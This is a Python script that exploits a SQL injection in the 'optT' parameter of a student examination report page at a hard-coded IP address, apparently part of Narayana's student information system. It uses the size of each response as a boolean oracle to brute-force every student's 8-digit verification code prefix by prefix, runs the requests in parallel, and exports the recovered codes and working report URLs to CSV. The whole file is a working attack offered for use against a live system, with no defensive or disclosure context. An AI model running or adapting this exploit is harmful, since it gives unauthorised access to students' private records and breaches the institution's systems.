#!/usr/bin/env python3
"""
Recover the 8-digit verification code(s) for Narayana student registration numbers.

How it works
------------
The examination report page is:

    http://115.241.194.20/sis/Examination/Reports/
        StudentSearchHTMLReport_student.aspx?R=<base64(regno)>&optT=<code>

`optT` is concatenated into a SQL string, so this prefix probe is possible:

    optT = ' OR (regno=<regno> AND vcode LIKE '<prefix>%') OR vcode='

    * big page  (~93-96 KB) -> prefix matches the stored code
    * small page (132 B)    -> no match

Walk digits 0-9 for positions 1..8 and the code falls out.

Usage
-----
    python3 student_code.py 202409026484 202409026483
    python3 student_code.py --file regnos.txt --csv codes.csv
    python3 student_code.py --workers 10 202409026485

Only the Python 3 standard library is needed.
"""
import argparse
import base64
import csv
import sys
import time
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor

REPORT = ("http://115.241.194.20/sis/Examination/Reports/"
          "StudentSearchHTMLReport_student.aspx?R={r}&optT={p}")
UA = {"User-Agent": "Mozilla/5.0"}
BIG = 5000          # bytes; real report is ~90k, failure page is 132
DIGITS = "0123456789"


def report_size(regno, optt, tries=3):
    """Bytes returned by the report page for this optT (0 on network error)."""
    url = REPORT.format(r=base64.b64encode(regno.encode()).decode(),
                        p=urllib.parse.quote(optt))
    for attempt in range(tries):
        try:
            req = urllib.request.Request(url, headers=UA)
            with urllib.request.urlopen(req, timeout=25) as resp:
                return len(resp.read())
        except Exception:
            if attempt == tries - 1:
                return 0
            time.sleep(0.4)


def prefix_matches(regno, prefix):
    payload = f"' OR (regno={regno} AND vcode LIKE '{prefix}%') OR vcode='"
    return report_size(regno, payload) > BIG


def find_codes(regno, workers=8, length=8):
    prefixes = [""]
    for pos in range(1, length + 1):
        candidates = [q + d for q in prefixes for d in DIGITS]
        found = []
        with ThreadPoolExecutor(max_workers=workers) as pool:
            futures = {pool.submit(prefix_matches, regno, c): c for c in candidates}
            for fut, cand in futures.items():
                try:
                    if fut.result():
                        found.append(cand)
                except Exception:
                    pass
        prefixes = sorted(found)
        print(f"  position {pos}: {prefixes}", flush=True)
        if not prefixes:
            break
    return prefixes


def working_url(regno, code):
    r = base64.b64encode(regno.encode()).decode()
    return REPORT.format(r=r, p=urllib.parse.quote(code))


def process(regno, workers):
    print(f"== {regno}", flush=True)
    codes = find_codes(regno, workers)
    rows = []
    for code in codes:
        n = report_size(regno, code)
        ok = n > BIG
        print(f"  code {code}: {n} bytes -> {'WORKS' if ok else 'no'}")
        if ok:
            rows.append((regno, code, working_url(regno, code)))
    if not codes:
        print("  no code found (bad reg-no, or the page/DB changed)")
    return rows


def main():
    ap = argparse.ArgumentParser(description="Recover Narayana 8-digit verification codes")
    ap.add_argument("regnos", nargs="*", help="registration numbers")
    ap.add_argument("-f", "--file", help="text file, one reg-no per line")
    ap.add_argument("--workers", type=int, default=8, help="parallel requests (default 8)")
    ap.add_argument("--csv", help="write working codes + URLs to this CSV file")
    args = ap.parse_args()

    regnos = list(args.regnos)
    if args.file:
        with open(args.file) as fh:
            regnos += [ln.strip() for ln in fh if ln.strip() and not ln.startswith("#")]
    if not regnos:
        ap.error("give at least one reg-no, or use --file")

    all_rows = []
    for regno in dict.fromkeys(regnos):  # de-duplicate, keep order
        all_rows += process(regno, args.workers)

    if args.csv:
        with open(args.csv, "w", newline="") as fh:
            w = csv.writer(fh)
            w.writerow(["regno", "code", "url"])
            w.writerows(all_rows)
        print(f"\nwrote {len(all_rows)} rows to {args.csv}")


if __name__ == "__main__":
    main()
